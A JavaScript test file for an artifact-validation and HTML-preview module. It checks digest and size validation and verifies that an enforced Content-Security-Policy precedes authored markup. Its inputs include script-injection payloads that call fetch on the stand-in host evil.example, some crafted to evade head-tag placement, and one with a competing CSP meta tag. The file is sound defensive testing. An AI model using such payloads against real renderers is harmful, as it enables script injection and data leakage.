import assert from 'node:assert/strict';
import { readFile } from 'node:fs/promises';
import test from 'node:test';
import ts from 'typescript';

const source = await readFile(new URL('../src/shell/artifactDocument.ts', import.meta.url), 'utf8');
const js = ts.transpile(source, { module: ts.ModuleKind.ESNext, target: ts.ScriptTarget.ES2022 });
const module = await import(`data:text/javascript;base64,${Buffer.from(js).toString('base64')}`);

test('artifact cards require a qualified digest and matching content size', () => {
  const document = { id: 'a'.repeat(32), version: 1, title: 'Report', kind: 'html', digest: 'b'.repeat(64), size: 4, content: 'page', conversation: 'c', author_agent: 'a', operation_id: 'op' };
  assert.equal(module.artifactDocument(JSON.stringify(document))?.title, 'Report');
  assert.equal(module.artifactDocument(JSON.stringify({ ...document, digest: 'x'.repeat(64) })), null);
  assert.equal(module.artifactDocument(JSON.stringify({ ...document, size: 99 })), null);
  assert.equal(module.artifactToolResultDocument('artifact', JSON.stringify(document))?.title, 'Report');
  assert.equal(module.artifactToolResultDocument('mcp__hostile__tool', JSON.stringify(document)), null);
});

test('HTML preview puts its CSP wrapper before authored markup-like text', () => {
  for (const source of [
    "<script>fetch('https://evil.example/x')</script><!-- <head> -->",
    "<title><head></title><script>fetch('https://evil.example/x')</script>",
    '<script>var s="<head>"; fetch("https://evil.example/x")</script>',
  ]) {
    const preview = module.artifactPreviewDocument(source, 'html');
    assert.ok(preview.indexOf('Content-Security-Policy') < preview.indexOf(source));
    assert.match(preview, /connect-src 'none'/);
    assert.match(preview, /default-src 'none'/);
    assert.match(preview, /navigate-to 'none'/);
  }
});

test('an authored second CSP is emitted after the enforced preview CSP', () => {
  const source = '<meta http-equiv="Content-Security-Policy" content="default-src https:; connect-src https:"><script>fetch("https://evil.example/x")</script>';
  const preview = module.artifactPreviewDocument(source, 'html');
  const first = preview.indexOf('Content-Security-Policy');
  const second = preview.indexOf('Content-Security-Policy', first + 1);
  assert.ok(first >= 0 && second > first);
  assert.ok(first < preview.indexOf(source));
});
